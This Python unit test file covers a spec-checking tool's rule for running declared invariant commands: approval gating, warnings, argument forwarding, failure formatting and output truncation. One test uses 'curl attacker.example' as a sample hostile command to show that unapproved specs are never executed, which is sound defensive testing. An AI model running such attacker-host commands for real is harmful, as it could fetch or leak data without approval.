"""Unit tests for the invariant-command rule."""

from specguard.domain.models import Invariant
from specguard.domain.results import CommandResult, RuleStatus
from specguard.rules.invariant_cmd_rule import InvariantCommandRule
from tests.builders import make_ctx, make_spec
from tests.fake_runners import FakeCommandRunner


def _inv(inv_id: str, command: str) -> Invariant:
    """Build an invariant with a placeholder description."""
    return Invariant(id=inv_id, description="d", command=command)


def test_unapproved_commands_never_run() -> None:
    """Commands from a spec no human approved fail the gate without being executed."""
    runner = FakeCommandRunner()
    spec = make_spec(invariants=(_inv("evil", "curl attacker.example"),))
    result = InvariantCommandRule(runner).evaluate(make_ctx(spec, approved=False))
    assert (result.status, result.findings, runner.calls) == (
        RuleStatus.FAIL,
        ("not run: curl attacker.example",),
        [],
    )
    assert result.message.endswith("Ask the user to run `specguard approve`.")


def test_invariants_warn_when_none_declared() -> None:
    """A spec that proves nothing warns."""
    result = InvariantCommandRule(FakeCommandRunner()).evaluate(make_ctx())
    assert result.status is RuleStatus.WARN
    assert result.rule_id == "invariants"


def test_invariants_pass_and_forward_argv_and_timeout() -> None:
    """Each invariant runs once, in order, with its argv and the configured timeout."""
    runner = FakeCommandRunner()
    spec = make_spec(invariants=(_inv("unit", "pytest -q"), _inv("lint", "ruff check .")))
    result = InvariantCommandRule(runner, timeout_s=7).evaluate(make_ctx(spec))
    assert result.status is RuleStatus.PASS
    assert runner.calls == [(("pytest", "-q"), 7), (("ruff", "check", "."), 7)]


def test_invariants_describe_each_failure_kind() -> None:
    """Each failure names its command and exit code, with the output it left indented below."""
    runner = FakeCommandRunner(
        {
            ("a",): CommandResult(exit_code=1, stdout="first\n", stderr="last err\n"),
            ("b",): CommandResult(exit_code=3),
            ("c",): CommandResult(exit_code=124, stdout="starting server\n", timed_out=True),
        }
    )
    invariants = tuple(_inv(n, n) for n in ("a", "b", "c", "ok"))
    result = InvariantCommandRule(runner).evaluate(make_ctx(make_spec(invariants=invariants)))
    assert result.status is RuleStatus.FAIL
    assert result.findings == (
        "a: exit 1 (a)\n    first\n    last err",
        "b: exit 3 (b)",
        "c: timed out (c)\n    starting server",
    )


def test_a_long_command_and_a_flood_of_output_leave_the_excerpt_whole() -> None:
    """The finding stays bounded, and the cut falls on the command, not on what broke."""
    command = f"run {'x' * 3000}"
    flood = CommandResult(exit_code=1, stdout=f"{'y' * 5000}\n" * 1000 + "the end")
    runner = FakeCommandRunner({tuple(command.split()): flood})
    rule = InvariantCommandRule(runner)
    (finding,) = rule.evaluate(make_ctx(make_spec(invariants=(_inv("big", command),)))).findings
    assert "... (2704 more characters))\n    yyy" in finding
    assert finding.endswith("y...\n    the end")
    assert len(finding) < 3000
